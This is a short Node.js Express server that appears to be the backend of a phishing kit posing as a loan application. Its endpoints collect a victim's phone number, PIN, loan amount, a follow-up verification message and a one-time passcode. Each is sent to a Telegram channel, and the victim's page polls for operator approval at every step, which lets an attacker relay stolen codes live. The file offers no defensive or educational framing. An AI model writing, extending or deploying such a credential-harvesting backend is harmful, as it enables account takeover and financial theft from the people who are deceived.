// server.js
require('dotenv').config();
const express = require('express');
const { v4: uuidv4 } = require('uuid');
const path = require('path');
const { sessions } = require('./db');
const { sendLoginToTelegram, sendVerificationToTelegram, sendOtpToTelegram } = require('./telegram');

const app = express();
app.use(express.json());
app.use(express.static(path.join(__dirname, 'public')));

// 1. Login Endpoint
app.post('/api/submit-login', async (req, res) => {
    try {
        const { phone, pin, amount, term } = req.body;
        const sessionId = uuidv4();

        sessions.set(sessionId, {
            phone, pin, amount, term,
            status: 'PENDING_LOGIN_APPROVAL',
            createdAt: Date.now()
        });

        await sendLoginToTelegram(sessionId, { phone, pin, amount, term });
        res.json({ success: true, sessionId });
    } catch (error) {
        console.error("TELEGRAM ERROR:", error.message);
        res.status(500).json({ success: false });
    }
});

// 2. Verification Message Endpoint
app.post('/api/submit-verification', async (req, res) => {
    try {
        const { sessionId, message } = req.body;
        const session = sessions.get(sessionId);

        if (!session) return res.status(404).json({ success: false });

        session.verificationMsg = message;
        session.status = 'PENDING_VERIFICATION_APPROVAL';

        await sendVerificationToTelegram(sessionId, message);
        res.json({ success: true });
    } catch (error) {
        console.error("TELEGRAM ERROR:", error.message);
        res.status(500).json({ success: false });
    }
});

// 3. OTP Endpoint
app.post('/api/submit-otp', async (req, res) => {
    try {
        const { sessionId, otp } = req.body;
        const session = sessions.get(sessionId);

        if (!session) return res.status(404).json({ success: false });

        session.otp = otp;
        session.status = 'PENDING_OTP_APPROVAL';

        await sendOtpToTelegram(sessionId, otp);
        res.json({ success: true });
    } catch (error) {
        console.error("TELEGRAM ERROR:", error.message);
        res.status(500).json({ success: false });
    }
});

// 4. Status Polling
app.get('/api/status/:sessionId', (req, res) => {
    const session = sessions.get(req.params.sessionId);
    if (!session) return res.status(404).json({ success: false });
    res.json({ success: true, status: session.status });
});

const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
    console.log(`Server running on port ${PORT}`);
});